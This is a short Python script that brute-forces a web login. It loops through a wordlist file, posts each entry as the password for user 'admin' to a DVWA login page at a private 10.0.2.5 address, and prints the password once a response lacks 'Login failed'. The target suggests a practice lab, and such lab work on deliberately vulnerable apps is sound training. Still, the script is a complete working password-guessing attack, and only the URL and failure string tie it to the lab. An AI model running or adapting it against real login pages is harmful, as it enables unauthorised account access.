#!/usr/bin/env python

import requests
import sys

target_url = "http://10.0.2.5/dvwa/login.php"
data_dict = {"username": "admin", "password": "", "Login": "submit"}

password_file = "passwords.txt"

try:
    with open(password_file, "r") as wordlist_file:
        for line in wordlist_file:
            word = line.strip()
            if not word:
                continue
            data_dict["password"] = word
            try:
                response = requests.post(target_url, data=data_dict, timeout=5)
                if "Login failed" not in response.content.decode('utf-8', errors='ignore'):
                    print(f"[+] Got the password --> {word}")
                    sys.exit(0)
            except requests.exceptions.RequestException as e:
                print(f"[!] Error during login attempt: {e}")
    
    print("[*] Reached end of wordlist without finding password")
except FileNotFoundError:
    print(f"[!] Error: Password file '{password_file}' not found")
except Exception as e:
    print(f"[!] Unexpected error: {e}")
